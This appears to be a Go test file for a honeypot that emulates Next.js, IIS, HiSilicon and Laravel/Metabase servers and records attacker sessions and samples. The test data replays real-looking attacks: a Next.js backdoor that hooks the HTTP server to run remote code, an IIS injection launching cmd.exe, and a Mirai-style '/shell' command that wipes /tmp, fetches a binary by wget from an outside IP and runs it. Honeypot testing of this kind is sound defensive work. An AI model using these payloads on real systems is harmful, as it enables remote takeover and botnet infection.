	install := `{"_prefix":"var _z=require('zlib');http.Server.prototype.emit=function(ev,req,res){if(req.url==='/_sw_rpc'){var _code=_z.inflateRawSync(buf).toString('utf8');Promise.resolve(Function(_code)()).then(function(o){res.end('RCE_B64:'+Buffer.from(String(o)).toString('base64'));});}};"}`
	req := httptest.NewRequest(http.MethodPost, "/", strings.NewReader(install))
	req.Header.Set("Next-Action", "x")
	req.RemoteAddr = "198.51.100.77:50001"
	srv.ServeHTTP(httptest.NewRecorder(), req)

	// Stage 2: POST raw-deflated complex async IIFE containing embedded Python exec()
	// and RegExp.exec() as application/octet-stream to /_sw_rpc.
	jsPayload := `const pyPayload = 'exec("import os,urllib.request;print(os.uname())")';
const bannerRe = /^SSH-2\.0-(\S+)/.exec("SSH-2.0-OpenSSH_9.6p1");
return (async () => {
  const out = ["=== LAN SCAN ==="];
  // complex async scan simulated via LLM
  return out.join("\n") + "\n";
})();`
	var compressed bytes.Buffer
	zw, err := flate.NewWriter(&compressed, flate.BestCompression)
	if err != nil {
		t.Fatal(err)
	}
	_, _ = zw.Write([]byte(jsPayload)) //nolint:errcheck // bytes.Buffer
	_ = zw.Close()                     //nolint:errcheck // bytes.Buffer

	rec := httptest.NewRecorder()
	req = httptest.NewRequest(http.MethodPost, "/_sw_rpc", bytes.NewReader(compressed.Bytes()))
	req.Header.Set("Content-Type", "application/octet-stream")
	req.RemoteAddr = "198.51.100.77:50002"
	srv.ServeHTTP(rec, req)

	if rec.Code != http.StatusOK {
		t.Fatalf("POST /_sw_rpc => %d body=%q", rec.Code, rec.Body.String())
	}
	wantBody := "RCE_B64:" + base64.StdEncoding.EncodeToString([]byte(simResult))
	if rec.Body.String() != wantBody {
		t.Fatalf("POST /_sw_rpc body = %q, want %q", rec.Body.String(), wantBody)
	}
	if llmCalls.Load() != 1 {
		t.Errorf("llmCalls = %d, want 1", llmCalls.Load())
	}
	if string(sampledJS) != jsPayload {
		t.Errorf("OnSample _sw_rpc.js = %q, want decompressed JS (saw names %v)", sampledJS, sampledNames)
	}

	// Verify session recorded _sw_rpc.js artifact, 1 LLM call, 1 LLM fallback, and 0 bogus shell commands.
	sessions, err := st.ListSessions(ctx, 10)
	if err != nil {
		t.Fatalf("ListSessions: %v", err)
	}
	var graftSess *store.Session
	for _, s := range sessions {
		if s.AuthMethod == "http/nextjs-backdoor" {
			graftSess = s
			break
		}
	}
	if graftSess == nil {
		t.Fatalf("missing http/nextjs-backdoor session in %+v", sessions)
	}
	if graftSess.LLMCalls != 1 {
		t.Errorf("graftSess.LLMCalls = %d, want 1", graftSess.LLMCalls)
	}
	events, err := st.ListEvents(ctx, graftSess.SID)
	if err != nil {
		t.Fatalf("ListEvents: %v", err)
	}
	var sawJSUpload bool
	for _, ev := range events {
		if ev.Kind == "cmd" {
			t.Errorf("unexpected shell command executed for complex IIFE: %q -> %q", ev.Input, ev.Output)
		}
		if ev.Kind == "http-upload" && strings.Contains(ev.Output, `filename="_sw_rpc.js"`) {
			sawJSUpload = true
		}
	}
	if !sawJSUpload {
		t.Errorf("missing http-upload event for _sw_rpc.js in %+v", events)
	}
	fbs, err := st.ListLLMFallbacksBySession(ctx, graftSess.SID)
	if err != nil || len(fbs) != 1 {
		t.Fatalf("ListLLMFallbacksBySession = %d, err=%v", len(fbs), err)
	}
	jsSum := sha256.Sum256([]byte(jsPayload))
	blob, err := st.GetBlob(ctx, jsSum[:])
	if err != nil || string(blob.Data) != jsPayload {
		t.Errorf("stored _sw_rpc.js blob = %+v, err=%v", blob, err)
	}
}

type testPipeListener struct {
	ch   chan net.Conn
	done chan struct{}
}

func (l *testPipeListener) Accept() (net.Conn, error) {
	select {
	case c := <-l.ch:
		return c, nil
	case <-l.done:
		return nil, net.ErrClosed
	}
}

func (l *testPipeListener) Close() error   { close(l.done); return nil }
func (l *testPipeListener) Addr() net.Addr { return &net.TCPAddr{IP: net.IPv4(127, 0, 0, 1), Port: 80} }

func TestWindows11IISAndRequestLineSanitizerEndToEnd(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	defer st.Close() //nolint:errcheck // in-memory store

	winEnv, err := windows11.New(nil, windows11.Config{})
	if err != nil {
		t.Fatalf("windows11.New: %v", err)
	}
	deck := holodeck.New(holodeck.Config{Store: st, Env: winEnv})
	srv := &Server{Runner: deck, Port: 80}

	// Verify sanitizeHTTP1RequestLine leaves valid lines and HTTP/2 alone while encoding raw spaces & stray %.
	if got := string(sanitizeHTTP1RequestLine([]byte("PRI * HTTP/2.0\r\n"))); got != "PRI * HTTP/2.0\r\n" {
		t.Errorf("HTTP/2 preface mutated: %q", got)
	}
	if got := string(sanitizeHTTP1RequestLine([]byte("GET /a b/%TEMP%/c HTTP/1.1\r\n"))); got != "GET /a%20b/%25TEMP%25/c HTTP/1.1\r\n" {
		t.Errorf("sanitized = %q", got)
	}

	// Serve over an in-memory net.Pipe listener to verify raw-wire requests with spaces and stray % reach IIS.
	ln := &testPipeListener{ch: make(chan net.Conn, 4), done: make(chan struct{})}
	serveDone := make(chan struct{})
	go func() {
		defer close(serveDone)
		_ = srv.Serve(ctx, ln, nil) //nolint:errcheck // stops on ctx cancellation
	}()

	sendRaw := func(rawReq string) string {
		t.Helper()
		client, server := net.Pipe()
		ln.ch <- server
		go func() {
			_, _ = client.Write([]byte(rawReq)) //nolint:errcheck // test pipe writer
		}()
		_ = client.SetReadDeadline(time.Now().Add(5 * time.Second)) //nolint:errcheck // test deadline
		resp, _ := io.ReadAll(client)                               //nolint:errcheck // test response read
		_ = client.Close()                                          //nolint:errcheck // test cleanup
		return string(resp)
	}

	// 1. Default root returns Microsoft-IIS/10.0.
	rootResp := sendRaw("GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
	if !strings.Contains(rootResp, "Server: Microsoft-IIS/10.0") || !strings.Contains(rootResp, "<title>IIS Windows</title>") {
		t.Fatalf("GET / unexpected response:\n%s", rootResp)
	}

	// 2. Raw-wire request containing unencoded spaces and %TEMP% in target (would 400 in raw net/http)
	// reaches IIS, executes in windows11's emulated cmd.exe, and returns output + custom header.
	rawTarget := "/(X(A))/:\u201d,1)\u2028Shared Sub New\u2028" +
		`Dim p=New System.Diagnostics.ProcessStartInfo("cmd.exe","/c echo %TEMP% && whoami")` + "\u2028" +
		`Dim r=HttpContext.Current.Response` + "\u2028" +
		`r.Headers("X-Test-Marker")="ok"` + "\u2028" +
		`r.Write(p.StandardOutput.ReadToEnd())` + "\u2028End Sub'/.../Windows/WinSxS/default.aspx"
	rawResp := sendRaw("GET " + rawTarget + " HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n")
	if !strings.Contains(rawResp, "HTTP/1.1 200 OK") {
		t.Fatalf("expected 200 OK for raw-space/%%TEMP%% request, got:\n%s", rawResp)
	}
	if !strings.Contains(rawResp, "X-Test-Marker: ok") {
		t.Errorf("missing simulated custom header in:\n%s", rawResp)
	}
	if !strings.Contains(rawResp, `iis apppool\defaultapppool`) {
		t.Errorf("missing simulated whoami output in:\n%s", rawResp)
	}
	if !sessionAs(t, st, "http/iis-nemesiis", "DefaultAppPool") {
		t.Errorf("expected recorded http/iis-nemesiis session as DefaultAppPool")
	}
	recs, err := st.ListUnsyncedRequestRecords(ctx, 20)
	if err != nil || len(recs) < 2 {
		t.Fatalf("request records = %d, err=%v", len(recs), err)
	}
}

// TestHiSiliconShellCompletesAfterClientDisconnect verifies that fire-and-forget
// HTTP scanners (such as JAWS/Mirai closing the socket immediately after
// GET /shell?...) cannot cancel command execution, outbound wget attempts, or
// sample capture mid-flight.
func TestHiSiliconShellCompletesAfterClientDisconnect(t *testing.T) {
	ctx := t.Context()
	st, err := store.Open(ctx, "")
	if err != nil {
		t.Fatalf("store.Open: %v", err)
	}
	defer st.Close() //nolint:errcheck // in-memory store

	hiEnv, err := hisilicon.New(nil, hisilicon.Config{})
	if err != nil {
		t.Fatalf("hisilicon.New: %v", err)
	}
	var sampled []string
	deck := holodeck.New(holodeck.Config{
		Store: st,
		Env:   hiEnv,
		OnSample: func(name, _ string, _, _ []byte) {
			sampled = append(sampled, name)
		},
	})
	srv := &Server{Runner: deck, Port: 80}

	sendDisconnected := func(target string) {
		t.Helper()
		canceledCtx, cancel := context.WithCancel(ctx)
		cancel()
		req := httptest.NewRequest(http.MethodGet, target, http.NoBody).WithContext(canceledCtx)
		req.RemoteAddr = "95.137.165.229:54321"
		req.Header.Set("User-Agent", "Hello, world")
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, req)
	}

	// 1. Replays http-2823508a57fc-8a07.json with an already-cancelled request context:
	// wget must still execute (and emit its Connecting/error output) rather than silently exiting 0.
	sendDisconnected("/shell?cd+/tmp;rm+-rf+*;wget+102.220.163.30/jaws;sh+/tmp/jaws")
	// 2. A staged file written after client disconnect must still trigger OnSample capture.
	const payload = "echo jaws-disconnect-fixture-0123456789\n"
	sendDisconnected("/shell?cd+/tmp;printf+" + url.QueryEscape("'%s'") + "+" + url.QueryEscape("'"+payload+"'") + "+>/tmp/jaws;sh+/tmp/jaws")

	sessions, err := st.ListSessions(ctx, 10)
	if err != nil {
		t.Fatalf("ListSessions: %v", err)
	}
	if len(sessions) != 2 {
		t.Fatalf("sessions = %d, want 2", len(sessions))
	}

	foundWgetAttempt := false
	for _, sess := range sessions {
		events, evErr := st.ListEvents(ctx, sess.SID)
		if evErr != nil {
			t.Fatalf("ListEvents(%s): %v", sess.SID, evErr)
		}
		for _, ev := range events {
			if ev.Kind == "cmd" && strings.Contains(ev.Input, "wget 102.220.163.30/jaws") {
				if !strings.Contains(ev.Output, "Connecting to 102.220.163.30") {
					t.Errorf("wget cmd event did not run after client disconnect: exit=%d out=%q", ev.ExitCode, ev.Output)
				}
				foundWgetAttempt = true
			}
		}
	}
	if !foundWgetAttempt {
		t.Fatal("missing wget cmd event in recorded sessions")
	}

	hash := sha256.Sum256([]byte(payload))
	blob, err := st.GetBlob(ctx, hash[:])
	if err != nil {
		t.Fatalf("sample blob not captured after client disconnect: %v", err)
	}
	if string(blob.Data) != payload {
		t.Errorf("captured blob = %q, want %q", blob.Data, payload)
	}
	if len(sampled) == 0 {
		t.Errorf("OnSample was not invoked after client disconnect")
	}
}

// TestFrontDoorRoutes checks Traefik's routing on Ubuntu's port 443.
func TestFrontDoorRoutes(t *testing.T) {
	srv, _ := newUbuntuServer(t, 443)
	get := func(target string) *httptest.ResponseRecorder {
		req := httptest.NewRequest(http.MethodGet, target, http.NoBody)
		req.RemoteAddr = "198.51.100.61:40000"
		req.Host = "192.0.2.10"
		rec := httptest.NewRecorder()
		srv.ServeHTTP(rec, req)
		return rec
	}
	env := get("/.env").Body.String()
	pw := regexp.MustCompile(`(?m)^DB_PASSWORD=(\S+)$`).FindStringSubmatch(env)
	if pw == nil || !strings.Contains(env, "DB_HOST=192.0.2.10") {
		t.Fatalf("/.env =\n%s", env)
	}
	if h, ok := leak.Parse(pw[1]); !ok || h.IP.String() != "198.51.100.61" {
		t.Errorf("leaked password %q parses as %+v, %t", pw[1], h, ok)
	}
	for _, tt := range []struct{ target, want string }{
		{"/api/session/properties", `"tag":"v0.58.23"`},
		{"/metabase/api/session/properties", `"tag":"v0.58.23"`},
		{"/metabase/", "<title>Metabase</title>"},
		{"/", "<title>Laravel</title>"},
	} {
		if rec := get(tt.target); !strings.Contains(rec.Body.String(), tt.want) {
			t.Errorf("GET %s => %d %.160q, want %q", tt.target, rec.Code, rec.Body.String(), tt.want)
		}
	}
	if rec := get("/run"); rec.Code != http.StatusMethodNotAllowed {
		t.Errorf("GET /run => %d, want the code runner's 405", rec.Code)
	}
}
